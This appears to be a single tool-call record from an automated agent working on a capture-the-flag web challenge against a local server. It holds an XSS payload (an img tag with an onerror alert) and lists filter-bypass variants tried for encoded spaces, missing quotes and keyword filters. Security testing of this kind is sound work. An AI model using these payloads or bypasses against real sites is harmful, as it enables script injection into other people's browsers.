# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 验证\u003cimg src=x onerror=alert(XSS)\u003e在浏览器中是否触发弹窗并回显flag","directly_call_identifier":"xss_img_onerror_alert_xss_verify","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32811","concurrent":3,"delay-seconds":0,"https":"auto","keyword":"flag","max-body-size":4096,"method":"GET","redirect-times":3,"timeout":10},"next_movements":[{"id":"xss_encoded_space_no_slash","op":"done"},{"id":"xss_no_quote_bypass","op":"done"},{"id":"xss_bypass_keyword_filter","op":"done"}]}
```

